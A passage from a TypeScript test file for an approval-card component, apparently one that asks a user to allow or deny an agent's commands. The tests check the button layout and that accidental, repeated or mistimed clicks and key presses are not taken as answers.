    vi.stubGlobal(
      'ResizeObserver',
      class {
        constructor(run: () => void) {
          watching.push(run)
        }
        observe() {}
        disconnect() {}
      },
    )
    width(684)
    renderWeb(<ApprovalCard item={ask()} />)
    // It is moved in the document, and a moved element loses the focus.
    const always = screen.getByRole('button', { name: 'Always allow' })
    always.focus()
    width(364)
    act(() => watching.forEach((run) => run()))
    expect(names()).toEqual(['Deny', 'Allow once', 'Add a reason', 'Always allow'])
    expect(always).toHaveFocus()
    vi.unstubAllGlobals()
  })

  // What request.css does with that count: two by two, three by three, or three and two.
  it.each<[string, Partial<Approval>, number]>([
    ['a command', {}, 4],
    ['a command in Ask mode', { permissionMode: 'ask' }, 5],
    ['a once-only request', { onceOnly: true }, 3],
    ['a plugin', { namespace: 'plugin' }, 2],
  ])(
    'are counted, so that none stands alone in its row, reason open or not: %s',
    async (_, extra, count) => {
      const user = userEvent.setup()
      renderWeb(<ApprovalCard item={ask(extra)} />)
      const row = document.querySelector<HTMLElement>('.req-acts')!
      const before = names()
      expect(before).toHaveLength(count)
      expect(row.dataset.count).toBe(String(count))
      const why = screen.queryByRole('button', { name: 'Add a reason', expanded: false })
      if (!why) return
      await answersFree()
      await user.click(why)
      expect(why).toHaveAttribute('aria-expanded', 'true')
      expect(names()).toEqual(before)
      expect(row.dataset.count).toBe(String(count))
      const css = readFileSync('src/web/styles/request.css', 'utf8')
      for (const odd of ['3', '5']) expect(css).toContain(`.req-acts[data-count='${odd}']`)
    },
  )

  it('gives each of several requests its own answers', () => {
    renderWeb(
      <ul>
        <ApprovalCard item={ask()} />
        <ApprovalCard item={ask({ id: 'ap2', command: 'make', onceOnly: true })} />
      </ul>,
    )
    const [first, second] = screen.getAllByRole('listitem')
    expect(within(first!).getByRole('button', { name: 'Always allow' })).toBeInTheDocument()
    expect(within(second!).queryByRole('button', { name: 'Always allow' })).toBeNull()
    expect(within(second!).getByRole('button', { name: 'Allow once' })).toBeInTheDocument()
  })
})

// jsdom lays nothing out: what the composer's panel does with little room is held to
// its rules here, and to a real window in the browser audit ("request-in-a-low-window").
describe('requests on the composer’s panel', () => {
  const stage = readFileSync('src/web/styles/chat-stage.css', 'utf8')
  const request = readFileSync('src/web/styles/request.css', 'utf8')
  const rule = (css: string, selector: string) => {
    const at = css.indexOf(`${selector} {`)
    expect(at, selector).toBeGreaterThan(-1)
    return css.slice(at, css.indexOf('}', at))
  }

  it('give way before the field, and the toolbar never', () => {
    const shrink = (selector: string) =>
      Number(/flex-shrink: (\d+)/.exec(rule(stage, selector))![1])
    expect(shrink('.chat-foot > *')).toBe(0)
    expect(shrink('.chat-composer > .chat-composer-input')).toBe(1)
    expect(shrink('.chat-foot > .chat-composer')).toBe(1)
    expect(rule(stage, '.chat-foot > .chat-queue')).toMatch(/shrink: 1000;[^]*overflow-y: auto/)
    expect(stage).toMatch(/\.chat-composer > \.req-dock,\s*\.chat-foot > \.chat-queue \{/)
  })

  it('leave the conversation its room, and fade where they go on', () => {
    expect(rule(request, '.req-dock')).toMatch(
      /max-height: calc\(var\(--shell-height, 100dvh\) \* 0\.55\)/,
    )
    expect(request).toMatch(/\[data-scroll-fade\]:where\(\.req-dock, [^{]*\{[^}]*mask-image/)
  })

  it('are not covered by the slash menu, which stands below them', () => {
    expect(rule(stage, '.req-dock:not(:empty) ~ .chat-slash')).toMatch(/position: static/)
  })
})

/** Two lists of one place, changed from outside. */
function Swap({ before, after }: { before: ReactNode; after: ReactNode }) {
  const [changed, setChanged] = useState(false)
  return (
    <>
      <i onClick={() => setChanged(true)} />
      {changed ? after : before}
    </>
  )
}

describe('answers that just moved, or a hand that was just elsewhere', () => {
  const resolve = vi.fn<typeof approvalMonitor.resolve>()
  /** jsdom lays nothing out: the answers stand below each other, `shifted` px down. */
  let shifted = 0
  beforeEach(() => {
    vi.useFakeTimers({
      shouldAdvanceTime: true,
      toFake: [
        'setTimeout',
        'clearTimeout',
        'setInterval',
        'clearInterval',
        'performance',
        'requestAnimationFrame',
        'cancelAnimationFrame',
      ],
    })
    shifted = 0
    vi.spyOn(HTMLElement.prototype, 'getBoundingClientRect').mockImplementation(function (
      this: HTMLElement,
    ) {
      const nth = [...document.querySelectorAll('.req-acts > *')].indexOf(this)
      const top = shifted + nth * 44
      const box = { x: 0, y: top, left: 0, top, width: 100, height: 36, right: 100 }
      return { ...box, bottom: top + 36, toJSON: () => box }
    })
    resolve.mockReset().mockResolvedValue(null)
    vi.spyOn(approvalMonitor, 'resolve').mockImplementation(resolve)
  })
  afterEach(() => {
    act(() => vi.runOnlyPendingTimers())
    vi.useRealTimers()
    vi.restoreAllMocks()
  })
  const setup = () => userEvent.setup({ advanceTimers: (ms) => void vi.advanceTimersByTime(ms) })
  const later = (ms = HOLD_MS) => act(() => void vi.advanceTimersByTime(ms))
  const ANSWERS = ['Deny', 'Allow once', 'Always allow', 'Allow and switch to Auto']
  /** With Tab, as the hand brings the focus there. */
  const goTo = async (user: ReturnType<typeof setup>, el: HTMLElement) => {
    await user.tab()
    for (let i = 0; i < 40 && document.activeElement !== el; i += 1) await user.tab()
    expect(el).toHaveFocus()
  }
  const PRESS = {
    click: (user: ReturnType<typeof setup>, el: HTMLElement) => user.click(el),
    'double click': (user: ReturnType<typeof setup>, el: HTMLElement) => user.dblClick(el),
    Enter: async (user: ReturnType<typeof setup>, el: HTMLElement) => {
      await goTo(user, el)
      await user.keyboard('{Enter}')
    },
    Space: async (user: ReturnType<typeof setup>, el: HTMLElement) => {
      await goTo(user, el)
      await user.keyboard(' ')
    },
  }
  const five = ask({ permissionMode: 'ask' })
  const button = (name: string) => screen.getAllByRole('button', { name })[0]!

  for (const [how, press] of Object.entries(PRESS)) {
    it.each(ANSWERS)(
      `take no ${how} on %s right after the reason opened, and do later`,
      async (name) => {
        const user = setup()
        renderWeb(<ApprovalCard item={five} />)
        later()
        await user.click(button('Add a reason'))
        await press(user, button(name))
        expect(resolve).not.toHaveBeenCalled()
        // Neither greyed nor announced as disabled meanwhile; a pointer leaves the focus alone.
        expect(button(name)).toBeEnabled()
        const byKey = how === 'Enter' || how === 'Space'
        expect(byKey ? button(name) : screen.getByRole('textbox')).toHaveFocus()
        later()
        expect(resolve).not.toHaveBeenCalled()
        await press(user, button(name))
        expect(resolve).toHaveBeenCalledTimes(1)
      },
    )
  }

  it.each(['added', 'taken away'])('take none after a request was %s', async (change) => {
    const user = setup()
    const [first, second] = [five, ask({ id: 'ap2', command: 'make' })]
    const list = (...items: Approval[]) => (
      <ul>
        {items.map((item) => (
          <ApprovalCard key={item.id} item={item} />
        ))}
      </ul>
    )
    const view = renderWeb(
      <Swap
        before={list(...(change === 'added' ? [second] : [first, second]))}
        after={list(...(change === 'added' ? [first, second] : [second]))}
      />,
    )
    later()
    act(() => view.container.querySelector('i')!.click())
    for (const press of Object.values(PRESS)) await press(user, button('Allow once'))
    expect(resolve).not.toHaveBeenCalled()
    later()
    await user.click(button('Allow once'))
    expect(resolve).toHaveBeenCalledTimes(1)
  })

  // A panel that stands on its foot moves its answers without a change of any size.
  it.each(Object.entries(PRESS))(
    'take no %s where they moved to, and do later',
    async (_, press) => {
      const user = setup()
      renderWeb(<ApprovalCard item={five} />)
      later()
      shifted = 40
      await press(user, button('Allow once'))
      expect(resolve).not.toHaveBeenCalled()
      later()
      await press(user, button('Allow once'))
      expect(resolve).toHaveBeenCalledTimes(1)
    },
  )

  it('take none where they grew, though their middle stays', async () => {
    const user = setup()
    const width = vi.spyOn(HTMLElement.prototype, 'offsetWidth', 'get').mockReturnValue(80)
    renderWeb(<ApprovalCard item={five} />)
    later()
    width.mockReturnValue(120)
    await user.click(button('Allow once'))
    expect(resolve).not.toHaveBeenCalled()
  })

  it('take one that did not move while other requests keep coming', async () => {
    const user = setup()
    const others = (n: number) =>
      Array.from({ length: n }, (_, i) => (
        <ApprovalCard key={i} item={ask({ id: `o${i}`, command: `make ${i}` })} />
      ))
    function Flood() {
      const [n, setN] = useState(0)
      return (
        <ul>
          <ApprovalCard item={five} />
          {others(n)}
          <i onClick={() => setN(n + 1)} />
        </ul>
      )
    }
    const view = renderWeb(<Flood />)
    later()
    for (let i = 0; i < 4; i += 1) {
      act(() => view.container.querySelector('i')!.click())
      later(250)
    }
    await user.click(button('Deny'))
    expect(resolve).toHaveBeenLastCalledWith(five, 'deny')
  })

  it('take a press half a second after the last move, however long they moved', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    // Slowly: never as much as a pixel at a time.
    for (let i = 0; i < 200; i += 1) {
      shifted += 0.4
      later(16)
    }
    await user.click(button('Allow once'))
    expect(resolve).not.toHaveBeenCalled()
    // The time runs from the move, not from the press that finds it.
    shifted += 40
    later(HOLD_MS + 50)
    await user.click(button('Allow once'))
    expect(resolve).toHaveBeenCalledTimes(1)
  })

  it.each(Object.entries(PRESS))(
    'take no %s of a hand that was just elsewhere',
    async (_, press) => {
      const user = setup()
      renderWeb(
        <>
          <button>Elsewhere</button>
          <ApprovalCard item={five} />
        </>,
      )
      later()
      await user.click(button('Elsewhere'))
      // Nor the third click of three, though the second was on this very answer.
      await press(user, button('Allow once'))
      await press(user, button('Allow once'))
      expect(resolve).not.toHaveBeenCalled()
      later()
      await press(user, button('Allow once'))
      expect(resolve).toHaveBeenCalledTimes(1)
    },
  )

  it('take a click that assistive technology sends, also after a press that did not count', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    // A press that did not count, let go on something else, is over.
    await user.pointer({ keys: '[MouseLeft>]', target: button('Deny') })
    await user.pointer({ keys: '[/MouseLeft]', target: document.body })
    fireEvent.keyDown(button('Deny'), { key: ' ' })
    fireEvent.keyUp(document.body, { key: ' ' })
    later()
    act(() => button('Deny').click())
    expect(resolve).toHaveBeenCalledTimes(1)
  })

  it('do not count a press that began before the time was over', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    await user.pointer({ keys: '[MouseLeft>]', target: button('Allow once') })
    later()
    await user.pointer({ keys: '[/MouseLeft]', target: button('Allow once') })
    expect(resolve).not.toHaveBeenCalled()
    // Nor a key that is kept down until it is over: a browser clicks at each repeat.
    later()
    await goTo(user, button('Allow once'))
    later()
    fireEvent.keyDown(button('Allow once'), { key: 'Enter', repeat: true })
    fireEvent.click(button('Allow once'))
    expect(resolve).not.toHaveBeenCalled()
    later()
    await user.keyboard('{Enter}')
    expect(resolve).toHaveBeenCalledTimes(1)
  })

  it('open the reason once for a double click, and send only a reason that is seen', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    await user.dblClick(button('Add a reason'))
    const field = screen.getByRole('textbox')
    // The Enter that opened it, kept down or pressed again, does not send it.
    field.focus()
    await user.keyboard('{Enter}')
    later()
    fireEvent.keyDown(field, { key: 'Enter', repeat: true })
    expect(resolve).not.toHaveBeenCalled()
    await user.type(field, 'keep it')
    later()
    await user.click(button('Add a reason'))
    expect(screen.queryByRole('textbox')).toBeNull()
    expect(button('Add a reason')).toHaveFocus()
    later()
    await user.click(button('Deny'))
    expect(resolve).toHaveBeenLastCalledWith(five, 'deny')
    later()
    // Opened again it is still there.
    await user.click(button('Add a reason'))
    expect(screen.getByRole('textbox')).toHaveValue('keep it')
    // The field took the focus by itself, so the first Enter is not taken.
    expect(screen.getByRole('textbox')).toHaveFocus()
    later()
    resolve.mockClear()
    await user.keyboard('{Enter}')
    expect(resolve).not.toHaveBeenCalled()
    later()
    await user.keyboard('{Enter}')
    expect(resolve).toHaveBeenLastCalledWith(five, 'deny', 'keep it')
  })

  // What is pressed first, and what the next presses of the same burst meet: for a
  // pointer the answer that lies there now, for a key whatever has the focus.
  const FIRST: Record<string, { ui: () => ReactElement; name: string }> = {
    'something that goes away and hands the focus on': {
      ui: () => {
        function Away() {
          const [there, setThere] = useState(true)
          const gone = () => {
            setThere(false)
            button('Always allow').focus()
          }
          return there ? <button onClick={gone}>First</button> : null
        }
        return <Away />
      },
      name: 'First',
    },
    'the X of a dialog opened from an answer': {
      ui: () => {
        function Sheet() {
          const [open, setOpen] = useState(false)
          return (
            <>
              <i
                onClick={() => {
                  button('Always allow').focus()
                  setOpen(true)
                }}
              />
              <Dialog open={open} onOpenChange={setOpen}>
                <DialogContent title="Sheet">Text</DialogContent>
              </Dialog>
            </>
          )
        }
        return <Sheet />
      },
      name: 'Close',
    },
    'Add a reason': { ui: () => <i />, name: 'Add a reason' },
  }
  const HAND = {
    mouse: (user: ReturnType<typeof setup>, el: HTMLElement) => user.click(el),
    touch: (user: ReturnType<typeof setup>, el: HTMLElement) =>
      user.pointer({ keys: '[TouchA]', target: el }),
    Enter: (user: ReturnType<typeof setup>) => user.keyboard('{Enter}'),
    Space: (user: ReturnType<typeof setup>) => user.keyboard(' '),
  }
  const BURSTS = Object.keys(FIRST).flatMap((first) =>
    Object.keys(HAND).flatMap((hand) => [2, 3, 5].map((times) => [first, hand, times] as const)),
  )
  it.each(BURSTS)('send nothing after %s by %s, %i times', async (first, hand, times) => {
    const { ui, name } = FIRST[first]!
    const press = HAND[hand as keyof typeof HAND]
    const pointer = hand === 'mouse' || hand === 'touch'
    for (const gap of [80, 260, 450]) {
      const user = setup()
      const view = renderWeb(
        <>
          <ApprovalCard item={five} />
          {ui()}
        </>,
      )
      act(() => view.container.querySelector('i')?.click())
      later()
      const target = button(name)
      if (!pointer) {
        await goTo(user, target)
        later()
      }
      await press(user, target)
      later(gap)
      const after = document.activeElement
      for (let i = 1; i < times; i += 1) {
        await press(user, button('Always allow'))
        later(gap)
      }
      // The focus is where one press leaves it.
      expect(document.activeElement).toBe(after)
      later(600 - gap)
      await user.keyboard('{Enter}')
      expect(resolve, `${gap} ms apart`).not.toHaveBeenCalled()
      view.unmount()
    }
  })

  it('take the second key press, or a click, when the focus came by itself', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    act(() => button('Allow once').focus())
    later(5000)
    await user.keyboard('{Enter}')
    expect(resolve).not.toHaveBeenCalled()
    later()
    await user.keyboard('{Enter}')
    expect(resolve).toHaveBeenCalledTimes(1)
    // The window that comes back gives the focus back to the same button.
    later()
    await goTo(user, button('Deny'))
    fireEvent.focusIn(button('Deny'))
    later()
    await user.keyboard('{Enter}')
    expect(resolve).toHaveBeenCalledTimes(1)
    later()
    await user.click(button('Deny'))
    expect(resolve).toHaveBeenCalledTimes(2)
  })

  // A busy page may hand the focus back after a Tab that was meant for what closed.
  it('take no key where a Tab right after another press brought the focus, but the next', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    await user.keyboard('{Escape}')
    await goTo(user, button('Allow once'))
    later()
    await user.keyboard('{Enter}')
    expect(resolve).not.toHaveBeenCalled()
    later()
    await user.keyboard('{Enter}')
    expect(resolve).toHaveBeenCalledTimes(1)
  })

  it.each(['let go elsewhere', 'made with the other button', 'under which the answer moved'])(
    'send nothing at Enter after a press %s',
    async (how) => {
      const user = setup()
      renderWeb(<ApprovalCard item={five} />)
      later()
      const target = button('Allow once')
      if (how === 'let go elsewhere') {
        await user.pointer({ keys: '[MouseLeft>]', target })
        await user.pointer({ keys: '[/MouseLeft]', target: document.body })
      } else if (how === 'made with the other button') {
        await user.pointer({ keys: '[MouseRight]', target })
      } else {
        await user.pointer({ keys: '[MouseLeft>]', target })
        shifted = 20
        await user.pointer({ keys: '[/MouseLeft]', target })
      }
      later()
      await user.keyboard('{Enter}')
      expect(resolve).not.toHaveBeenCalled()
    },
  )

  it('send nothing for a text typed with the focus on an answer', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    await goTo(user, button('Always allow'))
    later()
    for (const key of 'please go on with it') {
      await user.keyboard(key)
      later(130)
    }
    expect(resolve).not.toHaveBeenCalled()
  })

  it('take a Space that was kept down as one press', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    await goTo(user, button('Deny'))
    fireEvent.keyDown(button('Deny'), { key: ' ' })
    fireEvent.keyDown(button('Deny'), { key: ' ', repeat: true })
    fireEvent.keyUp(button('Deny'), { key: ' ' })
    fireEvent.click(button('Deny'))
    expect(resolve).toHaveBeenCalledTimes(1)
  })

  it('take a key where a click brought the focus', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    for (const open of [true, false]) {
      await user.click(button('Add a reason'))
      later()
      expect(screen.queryAllByRole('textbox')).toHaveLength(open ? 1 : 0)
    }
    // Closed by a click: the focus is on the button, and Enter opens it again.
    await user.keyboard('{Enter}')
    later()
    await user.click(screen.getByRole('textbox'))
    later()
    await user.keyboard('{Enter}')
    expect(resolve).toHaveBeenCalledExactlyOnceWith(five, 'deny')
  })

  it.each([
    [
      'held elsewhere and let go',
      () => {
        fireEvent.pointerDown(document.body)
        later()
        fireEvent.pointerUp(document.body)
      },
    ],
    [
      'taken over by a scroll',
      () => {
        fireEvent.pointerDown(document.body)
        fireEvent.pointerCancel(document.body)
      },
    ],
  ])('take no click right after a press that was %s', async (_, press) => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    press()
    await user.click(button('Allow once'))
    expect(resolve).not.toHaveBeenCalled()
  })

  it('take two clicks of assistive technology in a row as one', () => {
    renderWeb(<ApprovalCard item={five} />)
    later()
    act(() => button('Add a reason').click())
    act(() => button('Add a reason').click())
    expect(screen.getByRole('textbox')).toBeInTheDocument()
  })

  it('take no click where a phone’s window was just shifted', async () => {
    const shift = { offsetLeft: 0, offsetTop: 0, scale: 1 }
    vi.stubGlobal('visualViewport', shift)
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    shift.offsetTop = 80
    await user.click(button('Allow once'))
    vi.unstubAllGlobals()
    expect(resolve).not.toHaveBeenCalled()
  })

  it('are looked at only while there are any', () => {
    const { unmount } = renderWeb(<ApprovalCard item={five} />)
    const frames = vi.spyOn(window, 'requestAnimationFrame')
    later()
    expect(frames).toHaveBeenCalled()
    unmount()
    later()
    frames.mockClear()
    later()
    expect(frames).not.toHaveBeenCalled()
  })

  it('take no click right after an Escape', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    await user.keyboard('{Escape}')
    await user.click(button('Allow once'))
    expect(resolve).not.toHaveBeenCalled()
  })

  it('send a reason with the Enter right after its last word', async () => {
    const user = setup()
    renderWeb(<ApprovalCard item={five} />)
    later()
    await user.click(button('Add a reason'))
    for (const key of 'not on this one') {
      later(100)
      await user.keyboard(key)
    }
    const field = screen.getByRole('textbox')
    // An input method's Enter takes its suggestion.
    fireEvent.keyDown(field, { key: 'Enter', isComposing: true })
    expect(resolve).not.toHaveBeenCalled()
    await user.keyboard('{Enter}')
    expect(resolve).toHaveBeenCalledExactlyOnceWith(five, 'deny', 'not on this one')
  })
})
